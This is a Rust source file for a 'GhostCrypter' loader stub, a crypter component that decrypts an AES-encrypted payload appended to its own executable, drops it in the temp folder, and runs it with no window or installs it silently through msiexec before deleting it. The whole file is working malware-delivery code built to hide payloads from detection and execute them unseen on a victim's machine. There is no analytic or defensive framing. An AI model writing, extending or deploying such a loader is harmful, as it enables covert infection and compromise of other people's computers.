// GhostCrypter loader stub — no console, decrypts embedded payload, runs it, cleans up
#![windows_subsystem = "windows"]

use aes::Aes256;
use cbc::Decryptor;
use cipher::{block_padding::Pkcs7, BlockDecryptMut, KeyIvInit};
use std::fs;
use std::os::windows::process::CommandExt; // ✅ Required for creation_flags
use std::path::PathBuf;
use std::process::Command;

const MAGIC: &[u8; 8] = b"GHOSTLD!";
// ✅ UPDATED: Standard OLE2 Compound File Header for MSIs (D0 CF 11 E0)
const MSI_SIGNATURE: &[u8] = b"\xD0\xCF\x11\xE0"; 
const EXE_SIGNATURE: &[u8; 2] = b"MZ";

fn main() {
    let exe_path = match std::env::current_exe() {
        Ok(p) => p,
        Err(_) => return,
    };

    let data = match fs::read(&exe_path) {
        Ok(d) => d,
        Err(_) => return,
    };

    // Find MAGIC at end-region
    let pos = match find_last(&data, MAGIC) {
        Some(p) => p + MAGIC.len(),
        None => return,
    };

    // ✅ Syntax Fix: return; (not return,)
    if pos + 64 + 16 > data.len() {
        return;
    }

    // Parse: key hex (64) + IV (16) + ciphertext
    let key_hex_bytes = &data[pos..pos + 64];
    let key = match hex_decode(key_hex_bytes) {
        Some(k) if k.len() == 32 => k,
        _ => return,
    };
    let iv = &data[pos + 64..pos + 80];
    let ciphertext = &data[pos + 80..];

    // Decrypt AES-256-CBC
    let decryptor = match Decryptor::<Aes256>::new_from_slices(&key, iv) {
        Ok(d) => d,
        Err(_) => return,
    };
    let mut buf = vec![0u8; ciphertext.len()];
    let plaintext = match decryptor.decrypt_padded_b2b_mut::<Pkcs7>(ciphertext, &mut buf) {
        Ok(p) => p.to_vec(),
        Err(_) => return,
    };

    // ✅ DETECT PAYLOAD TYPE BY SIGNATURE
    let (ext, is_msi) = detect_payload(&plaintext);
    
    // Write payload to temp with correct extension
    let name = format!(
        "~{}.{}",
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.subsec_nanos())
            .unwrap_or(0),
        ext
    );
    let tmp: PathBuf = std::env::temp_dir().join(name);

    // ✅ Syntax Fix: return; (not return,)
    if fs::write(&tmp, &plaintext).is_err() {
        return;
    }

    // ✅ LAUNCH BASED ON TYPE
    if is_msi {
        run_msiexec(&tmp)
    } else {
        run_direct(&tmp)
    }

    // Cleanup after execution
    let _ = fs::remove_file(&tmp);
}

// ✅ Detect if payload is MSI or EXE
fn detect_payload(data: &[u8]) -> (&str, bool) {
    // ✅ Check for OLE2 Header (Standard MSI files start with D0 CF 11 E0)
    if data.len() >= 4 && data[..4] == *MSI_SIGNATURE {
        ("msi", true)
    } else if data.len() >= 2 && data[..2] == *EXE_SIGNATURE {
        ("exe", false)
    } else {
        // Default to EXE for unknown types
        ("exe", false)
    }
}

// ✅ Run MSI installer silently
fn run_msiexec(path: &PathBuf) {
    let _ = Command::new("msiexec")
        .args([
            "/i",           // Install
            path.to_str().unwrap(),
            "/qn",          // Quiet (no UI)
            "/norestart",   // Don't restart on finish
        ])
        .creation_flags(0x0800_0000) // CREATE_NO_WINDOW (hidden console)
        .spawn()
        .and_then(|mut c| c.wait());
}

// ✅ Run EXE directly (hidden)
fn run_direct(path: &PathBuf) {
    let mut child = match Command::new(path)
        .creation_flags(0x0800_0000) // CREATE_NO_WINDOW
        .spawn() {
        Ok(c) => c,
        Err(_) => return,
    };
    let _ = child.wait();
}

// ✅ Find MAGIC marker from the end
fn find_last(haystack: &[u8], needle: &[u8]) -> Option<usize> {
    haystack.windows(needle.len()).rposition(|w| w == needle)
}

// ✅ Decode hex string to bytes
fn hex_decode(s: &[u8]) -> Option<Vec<u8>> {
    let mut out = Vec::with_capacity(s.len() / 2);
    let mut i = 0;
    while i + 1 < s.len() {
        let hi = (s[i] as char).to_digit(16)?;
        let lo = (s[i + 1] as char).to_digit(16)?;
        out.push((hi * 16 + lo) as u8);
        i += 2;
    }
    Some(out)
}
